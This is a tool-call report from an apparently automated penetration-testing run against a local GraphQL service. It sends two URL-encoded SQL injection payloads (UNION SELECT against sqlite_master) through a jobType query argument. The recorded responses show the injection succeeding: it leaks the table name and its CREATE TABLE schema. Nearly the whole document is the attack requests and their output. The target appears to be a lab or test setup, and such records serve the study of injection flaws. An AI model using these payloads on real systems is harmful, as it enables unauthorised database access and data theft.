# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-3-1
- **Call ID**: 3ETjoiKqiHojcGqESLNRCxmh2oT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32841
concurrent: 2
delay-seconds: 0
https: auto
keyword: jobs
max-body-size: 8192
method: GET
paths: |-
    /graphql?query=%7Bjobs(jobType%3A%22'%20UNION%20SELECT%20NULL%2Cname%2CNULL%2CNULL%20FROM%20sqlite_master--%20%22)%7Bname%7D%7D
    /graphql?query=%7Bjobs(jobType%3A%22'%20UNION%20SELECT%20NULL%2Csql%2CNULL%2CNULL%20FROM%20sqlite_master--%20%22)%7Bname%7D%7D
redirect-times: 3
timeout: 15
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 2
[info] Concurrency: 2, Delay: 0.00s, Timeout: 15s
[info] Starting concurrent batch requests...
[info] [2/2] /graphql?query=%7Bjobs(jobType%3A%22'%20UNION%20SELECT%20NULL%2Csql%2CNULL%2CNULL%20FROM%20sqlite_master--%20%22)%7Bname%7D%7D -> Status: 200, Size: 159 bytes
[info] [1/2] /graphql?query=%7Bjobs(jobType%3A%22'%20UNION%20SELECT%20NULL%2Cname%2CNULL%2CNULL%20FROM%20sqlite_master--%20%22)%7Bname%7D%7D -> Status: 200, Size: 38 bytes
[info] === Batch Request Summary ===
[info] Total: 2, Success: 2, Filtered: 0, Errors: 0
[info] Request #2: Found keyword 'jobs' in response
[info] Request #2: Found keyword 'jobs' in response
[info] Request #1: Found keyword 'jobs' in response
[info] Request #1: Found keyword 'jobs' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-3922644810.txt
[info] === Batch HTTP Request Results ===
Total Requests: 2
Successful: 2
Filtered: 0
Errors: 0

--- Request #2 ---
Path: /graphql?query=%7Bjobs(jobType%3A%22'%20UNION%20SELECT%20NULL%2Csql%2CNULL%2CNULL%20FROM%20sqlite_master--%20%22)%7Bname%7D%7D
Status: 200
Size: 159 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
date: Sun, 31 May 2026 06:40:28 GMT
server: uvicorn
content-type: application/json
Content-Length: 159

{"data": {"jobs": [{"name": "CREATE TABLE jobs (\n        id INTEGER PRIMARY KEY,\n        name TEXT,\n        type TEXT,\n        description TEXT\n    )"}]}}

Keyword Match [jobs]:
   4 | content-type: application/json
   5 | Content-Length: 159
   6 | 
   7 > {"data": {"jobs": [{"name": "CREATE TABLE jobs (\n        id INTEGER PRIMARY KEY,\n        name TEXT,\n        type TEXT,\n        description TEXT\n    )"}]}}
                   ^~~~~                                                                                                                                              


Keyword Match [jobs]:
   4 | content-type: application/json
   5 | Content-Length: 159
   6 | 
   7 > {"data": {"jobs": [{"name": "CREATE TABLE jobs (\n        id INTEGER PRIMARY KEY,\n        name TEXT,\n        type TEXT,\n        description TEXT\n    )"}]}}
                                                  ^~~~~                                                                                                               


--- Request #1 ---
Path: /graphql?query=%7Bjobs(jobType%3A%22'%20UNION%20SELECT%20NULL%2Cname%2CNULL%2CNULL%20FROM%20sqlite_master--%20%22)%7Bname%7D%7D
Status: 200
Size: 38 bytes
HTTPS: false
Response:
HTTP/1.1 200 OK
date: Sun, 31 May 2026 06:40:28 GMT
server: uvicorn
content-type: application/json
Content-Length: 38

{"data": {"jobs": [{"name": "jobs"}]}}

Keyword Match [jobs]:
   4 | content-type: application/json
   5 | Content-Length: 38
   6 | 
   7 > {"data": {"jobs": [{"name": "jobs"}]}}
                   ^~~~~                     


Keyword Match [jobs]:
   4 | content-type: application/json
   5 | Content-Length: 38
   6 | 
   7 > {"data": {"jobs": [{"name": "jobs"}]}}
                                     ^~~~~   



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 2      /graphql?query=%7Bjobs(jobType%3A%22'%20UNION...   200      159       
[info] 1      /graphql?query=%7Bjobs(jobType%3A%22'%20UNION...   200      38        
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
